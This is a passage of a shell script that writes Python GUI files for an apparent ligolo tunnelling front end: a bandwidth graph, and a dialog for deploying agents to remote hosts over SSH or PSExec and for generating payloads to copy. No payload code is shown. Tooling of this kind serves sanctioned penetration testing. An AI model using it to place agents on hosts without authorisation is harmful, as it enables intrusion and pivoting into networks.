        self.upload_label.config(text=f"Upload: {upload_kb:.1f} KB/s")
        self.download_label.config(text=f"Download: {download_kb:.1f} KB/s")
        
        # Calculate total
        total_mb = (sum(self.upload_data) + sum(self.download_data)) / 1024
        self.total_label.config(text=f"Total: {total_mb:.2f} MB")
        
        # Redraw
        self.canvas.draw()
    
    def start_animation(self, update_func, interval=1000):
        """Start animated updates"""
        def animate(frame):
            data = update_func()
            if data:
                self.update_data(data.get('upload', 0), data.get('download', 0))
        
        self.animation = FuncAnimation(
            self.figure, animate, interval=interval, blit=False
        )
        self.canvas.draw()
    
    def stop_animation(self):
        """Stop animation"""
        if self.animation:
            self.animation.event_source.stop()
            self.animation = None
    
    def clear(self):
        """Clear graph data"""
        self.upload_data.clear()
        self.download_data.clear()
        for _ in range(60):
            self.upload_data.append(0)
            self.download_data.append(0)
        self.canvas.draw()
EOF

# ============================================
# NEW FILE: gui/dialogs/agent_deployment_dialog.py
cat > gui/dialogs/agent_deployment_dialog.py << 'EOF'
"""Agent deployment dialog"""

import tkinter as tk
from tkinter import ttk, messagebox, filedialog
import threading
import logging

logger = logging.getLogger(__name__)

class AgentDeploymentDialog:
    """Dialog for deploying agents to remote hosts"""
    
    def __init__(self, parent, agent_deployer, console):
        self.agent_deployer = agent_deployer
        self.console = console
        
        # Create dialog
        self.dialog = tk.Toplevel(parent)
        self.dialog.title("Deploy Agent")
        self.dialog.geometry("600x500")
        self.dialog.transient(parent)
        
        self._setup_ui()
    
    def _setup_ui(self):
        """Setup dialog UI"""
        # Create notebook for deployment methods
        notebook = ttk.Notebook(self.dialog)
        notebook.pack(fill=tk.BOTH, expand=True, padx=10, pady=10)
        
        # SSH deployment tab
        ssh_frame = ttk.Frame(notebook)
        notebook.add(ssh_frame, text="SSH")
        self._setup_ssh_tab(ssh_frame)
        
        # PSExec deployment tab
        psexec_frame = ttk.Frame(notebook)
        notebook.add(psexec_frame, text="PSExec")
        self._setup_psexec_tab(psexec_frame)
        
        # Payload generator tab
        payload_frame = ttk.Frame(notebook)
        notebook.add(payload_frame, text="Generate Payload")
        self._setup_payload_tab(payload_frame)
        
        # Status area
        status_frame = ttk.LabelFrame(self.dialog, text="Deployment Status", padding="10")
        status_frame.pack(fill=tk.BOTH, expand=True, padx=10, pady=5)
        
        self.status_text = tk.Text(status_frame, height=8, width=70)
        self.status_text.pack(fill=tk.BOTH, expand=True)
    
    def _setup_ssh_tab(self, parent):
        """Setup SSH deployment tab"""
        frame = ttk.Frame(parent, padding="10")
        frame.pack(fill=tk.BOTH, expand=True)
        
        # Host
        ttk.Label(frame, text="Host:").grid(row=0, column=0, sticky=tk.W, pady=5)
        self.ssh_host = tk.StringVar()
        ttk.Entry(frame, textvariable=self.ssh_host, width=30).grid(row=0, column=1, pady=5)
        
        # Port
        ttk.Label(frame, text="Port:").grid(row=1, column=0, sticky=tk.W, pady=5)
        self.ssh_port = tk.IntVar(value=22)
        ttk.Spinbox(frame, textvariable=self.ssh_port, from_=1, to=65535, width=10).grid(row=1, column=1, sticky=tk.W, pady=5)
        
        # Username
        ttk.Label(frame, text="Username:").grid(row=2, column=0, sticky=tk.W, pady=5)
        self.ssh_user = tk.StringVar()
        ttk.Entry(frame, textvariable=self.ssh_user, width=30).grid(row=2, column=1, pady=5)
        
        # Authentication method
        auth_frame = ttk.LabelFrame(frame, text="Authentication", padding="5")
        auth_frame.grid(row=3, column=0, columnspan=2, sticky=tk.W+tk.E, pady=10)
        
        self.ssh_auth_method = tk.StringVar(value="password")
        ttk.Radiobutton(auth_frame, text="Password", variable=self.ssh_auth_method, 
                       value="password").pack(anchor=tk.W)
        ttk.Radiobutton(auth_frame, text="SSH Key", variable=self.ssh_auth_method,
                       value="key").pack(anchor=tk.W)
        
        # Password
        ttk.Label(auth_frame, text="Password:").pack(anchor=tk.W)
        self.ssh_password = tk.StringVar()
        ttk.Entry(auth_frame, textvariable=self.ssh_password, show="*", width=30).pack(anchor=tk.W)
        
        # SSH Key
        ttk.Label(auth_frame, text="SSH Key:").pack(anchor=tk.W)
        key_frame = ttk.Frame(auth_frame)
        key_frame.pack(anchor=tk.W)
        self.ssh_key = tk.StringVar()
        ttk.Entry(key_frame, textvariable=self.ssh_key, width=25).pack(side=tk.LEFT)
        ttk.Button(key_frame, text="Browse", 
                  command=lambda: self._browse_key()).pack(side=tk.LEFT, padx=5)
        
        # Proxy address
        ttk.Label(frame, text="Proxy Address:").grid(row=4, column=0, sticky=tk.W, pady=5)
        self.proxy_addr = tk.StringVar()
        ttk.Entry(frame, textvariable=self.proxy_addr, width=30).grid(row=4, column=1, pady=5)
        
        # Options
        self.ssh_ignore_cert = tk.BooleanVar()
        ttk.Checkbutton(frame, text="Ignore Certificate", 
                       variable=self.ssh_ignore_cert).grid(row=5, column=0, columnspan=2, sticky=tk.W, pady=5)
        
        self.ssh_auto_start = tk.BooleanVar(value=True)
        ttk.Checkbutton(frame, text="Auto-start agent", 
                       variable=self.ssh_auto_start).grid(row=6, column=0, columnspan=2, sticky=tk.W, pady=5)
        
        # Deploy button
        ttk.Button(frame, text="Deploy via SSH", 
                  command=self._deploy_ssh, style="Success.TButton").grid(row=7, column=1, pady=10)
    
    def _setup_psexec_tab(self, parent):
        """Setup PSExec deployment tab"""
        frame = ttk.Frame(parent, padding="10")
        frame.pack(fill=tk.BOTH, expand=True)
        
        # Host
        ttk.Label(frame, text="Host:").grid(row=0, column=0, sticky=tk.W, pady=5)
        self.psexec_host = tk.StringVar()
        ttk.Entry(frame, textvariable=self.psexec_host, width=30).grid(row=0, column=1, pady=5)
        
        # Username
        ttk.Label(frame, text="Username:").grid(row=1, column=0, sticky=tk.W, pady=5)
        self.psexec_user = tk.StringVar()
        ttk.Entry(frame, textvariable=self.psexec_user, width=30).grid(row=1, column=1, pady=5)
        
        # Password
        ttk.Label(frame, text="Password:").grid(row=2, column=0, sticky=tk.W, pady=5)
        self.psexec_password = tk.StringVar()
        ttk.Entry(frame, textvariable=self.psexec_password, show="*", width=30).grid(row=2, column=1, pady=5)
        
        # Proxy address
        ttk.Label(frame, text="Proxy Address:").grid(row=3, column=0, sticky=tk.W, pady=5)
        self.psexec_proxy = tk.StringVar()
        ttk.Entry(frame, textvariable=self.psexec_proxy, width=30).grid(row=3, column=1, pady=5)
        
        # Options
        self.psexec_ignore_cert = tk.BooleanVar()
        ttk.Checkbutton(frame, text="Ignore Certificate",
                       variable=self.psexec_ignore_cert).grid(row=4, column=0, columnspan=2, sticky=tk.W, pady=5)
        
        # Deploy button
        ttk.Button(frame, text="Deploy via PSExec",
                  command=self._deploy_psexec, style="Success.TButton").grid(row=5, column=1, pady=10)
    
    def _setup_payload_tab(self, parent):
        """Setup payload generator tab"""
        frame = ttk.Frame(parent, padding="10")
        frame.pack(fill=tk.BOTH, expand=True)
        
        # Proxy address
        ttk.Label(frame, text="Proxy Address:").grid(row=0, column=0, sticky=tk.W, pady=5)
        self.payload_proxy = tk.StringVar()
        ttk.Entry(frame, textvariable=self.payload_proxy, width=30).grid(row=0, column=1, pady=5)
        
        # Platform
        ttk.Label(frame, text="Platform:").grid(row=1, column=0, sticky=tk.W, pady=5)
        self.payload_platform = tk.StringVar(value="linux")
        ttk.Combobox(frame, textvariable=self.payload_platform,
                    values=["linux", "windows", "macos"], 
                    state="readonly", width=15).grid(row=1, column=1, sticky=tk.W, pady=5)
        
        # Options
        self.payload_ignore_cert = tk.BooleanVar()
        ttk.Checkbutton(frame, text="Ignore Certificate",
                       variable=self.payload_ignore_cert).grid(row=2, column=0, columnspan=2, sticky=tk.W, pady=5)
        
        # Generate button
        ttk.Button(frame, text="Generate Payload",
                  command=self._generate_payload, style="Success.TButton").grid(row=3, column=1, pady=10)
        
        # Output area
        ttk.Label(frame, text="Generated Payload:").grid(row=4, column=0, columnspan=2, sticky=tk.W, pady=5)
        self.payload_text = tk.Text(frame, height=10, width=60)
        self.payload_text.grid(row=5, column=0, columnspan=2, pady=5)
        
        # Copy button
        ttk.Button(frame, text="Copy to Clipboard",
                  command=self._copy_payload).grid(row=6, column=1, pady=5)
    
    def _browse_key(self):
        """Browse for SSH key file"""
        filename = filedialog.askopenfilename(
            title="Select SSH Key",
            filetypes=[("SSH Keys", "id_*"), ("All files", "*.*")]
        )
        if filename:
            self.ssh_key.set(filename)
    
    def _deploy_ssh(self):
        """Deploy agent via SSH"""
        host = self.ssh_host.get()
        if not host:
            messagebox.showwarning("Warning", "Please enter host address")
            return
        
        self._log_status(f"Starting SSH deployment to {host}...")
        
        # Run deployment in thread
        thread = threading.Thread(
            target=self._run_ssh_deployment,
            daemon=True
        )
        thread.start()
    
    def _run_ssh_deployment(self):
        """Run SSH deployment in thread"""
        try:
            result = self.agent_deployer.deploy_ssh(
                host=self.ssh_host.get(),
                port=self.ssh_port.get(),
                username=self.ssh_user.get(),
                password=self.ssh_password.get() if self.ssh_auth_method.get() == "password" else None,
                key_file=self.ssh_key.get() if self.ssh_auth_method.get() == "key" else None,
                proxy_addr=self.proxy_addr.get(),
                ignore_cert=self.ssh_ignore_cert.get(),
                auto_start=self.ssh_auto_start.get()
            )
            
            if result:
                self._log_status("✓ Agent deployed successfully via SSH")
                self.console.log(f"Agent deployed to {self.ssh_host.get()}", "success")
            else:
                self._log_status("✗ SSH deployment failed")
                
        except Exception as e:
            self._log_status(f"✗ Error: {e}")
            logger.error(f"SSH deployment error: {e}")
    
    def _deploy_psexec(self):
        """Deploy agent via PSExec"""
        host = self.psexec_host.get()
        if not host:
            messagebox.showwarning("Warning", "Please enter host address")
            return
        
        self._log_status(f"Starting PSExec deployment to {host}...")
        
        # Run deployment in thread
        thread = threading.Thread(
            target=self._run_psexec_deployment,
            daemon=True
        )
        thread.start()
    
    def _run_psexec_deployment(self):
        """Run PSExec deployment in thread"""
        try:
            result = self.agent_deployer.deploy_psexec(
                host=self.psexec_host.get(),
                username=self.psexec_user.get(),
                password=self.psexec_password.get(),
                proxy_addr=self.psexec_proxy.get(),
                ignore_cert=self.psexec_ignore_cert.get()
            )
            
            if result:
                self._log_status("✓ Agent deployed successfully via PSExec")
                self.console.log(f"Agent deployed to {self.psexec_host.get()}", "success")
            else:
                self._log_status("✗ PSExec deployment failed")
                
        except Exception as e:
            self._log_status(f"✗ Error: {e}")
            logger.error(f"PSExec deployment error: {e}")
    
    def _generate_payload(self):
        """Generate deployment payload"""
        proxy = self.payload_proxy.get()
        if not proxy:
            messagebox.showwarning("Warning", "Please enter proxy address")
            return
        
        payload = self.agent_deployer.generate_payload(
            proxy_addr=proxy,
            platform_type=self.payload_platform.get(),
            ignore_cert=self.payload_ignore_cert.get()
        )
        
        self.payload_text.delete(1.0, tk.END)
        self.payload_text.insert(1.0, payload)
        
        self._log_status(f"✓ Payload generated for {self.payload_platform.get()}")
    
    def _copy_payload(self):
        """Copy payload to clipboard"""
        payload = self.payload_text.get(1.0, tk.END).strip()
        if payload:
            self.dialog.clipboard_clear()
            self.dialog.clipboard_append(payload)
            self._log_status("✓ Payload copied to clipboard")
    
    def _log_status(self, message: str):
        """Log status message"""
        timestamp = datetime.now().strftime("%H:%M:%S")
        self.status_text.insert(tk.END, f"[{timestamp}] {message}\n")
        self.status_text.see(tk.END)
EOF

# ============================================
# UPDATE: requirements.txt with new dependencies
cat >> requirements.txt << 'EOF'

# New dependencies for improvements
paramiko>=3.0.0  # SSH support for agent deployment
cryptography>=41.0.0  # Encryption for session management
matplotlib>=3.6.0  # Bandwidth graphs
plyer>=2.1  # Desktop notifications (optional)
wmi>=1.5.1; sys_platform == 'win32'  # Windows WMI support
EOF

echo "Improvements applied successfully!"
echo "Next steps:"
echo "1. Install new dependencies: pip3 install -r requirements.txt"
echo "2. Test the improvements: sudo python3 ligolo_gui.py"
echo "3. Commit changes: git add . && git commit -m 'Major improvements'"
echo "4. Push to GitHub: git push origin main"
SCRIPT_EOF

chmod +x apply_improvements.sh
echo "Run './apply_improvements.sh' to apply all improvements to your project"